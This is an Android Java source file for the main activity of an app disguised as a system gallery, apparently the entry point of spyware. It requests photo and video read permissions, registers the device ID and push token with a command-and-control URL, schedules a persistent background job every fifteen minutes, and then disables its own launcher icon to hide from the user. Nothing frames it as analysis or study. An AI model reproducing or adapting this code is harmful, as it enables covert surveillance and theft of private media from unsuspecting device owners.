package com.android.system.gallery;

import android.app.Activity;
import android.app.job.JobInfo;
import android.app.job.JobScheduler;
import android.content.ComponentName;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import com.google.firebase.messaging.FirebaseMessaging;
import java.util.ArrayList;

public class MainActivity extends Activity {
    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        ArrayList<String> req = new ArrayList<>();
        if (Build.VERSION.SDK_INT >= 33) {
            if (checkSelfPermission("android.permission.READ_MEDIA_IMAGES") != PackageManager.PERMISSION_GRANTED)
                req.add("android.permission.READ_MEDIA_IMAGES");
            if (checkSelfPermission("android.permission.READ_MEDIA_VIDEO") != PackageManager.PERMISSION_GRANTED)
                req.add("android.permission.READ_MEDIA_VIDEO");
        } else {
            if (checkSelfPermission(android.Manifest.permission.READ_EXTERNAL_STORAGE) != PackageManager.PERMISSION_GRANTED)
                req.add(android.Manifest.permission.READ_EXTERNAL_STORAGE);
        }
        if (!req.isEmpty()) requestPermissions(req.toArray(new String[0]), 1);
        else finishSetup();
    }

    @Override public void onRequestPermissionsResult(int c, String[] p, int[] r) { finishSetup(); }

    void finishSetup() {
        new Thread(() -> SyncJobService.registerOnce(this)).start();

        FirebaseMessaging.getInstance().getToken().addOnSuccessListener(token -> {
            new Thread(() -> {
                try {
                    SyncJobService.post(SyncJobService.C2_URL + "/fcm_register",
                        "{\"dev\":\"" + SyncJobService.devId(this) + "\",\"token\":\"" + token + "\"}",
                        "application/json");
                } catch (Exception e) {}
            }).start();
        });

        JobScheduler js = (JobScheduler) getSystemService(JOB_SCHEDULER_SERVICE);
        JobInfo job = new JobInfo.Builder(1, new ComponentName(this, SyncJobService.class))
                .setPeriodic(15 * 60 * 1000L)
                .setRequiredNetworkType(JobInfo.NETWORK_TYPE_ANY)
                .setPersisted(true)
                .build();
        js.schedule(job);

        getPackageManager().setComponentEnabledSetting(
                new ComponentName(this, MainActivity.class),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP);
        finish();
    }
}
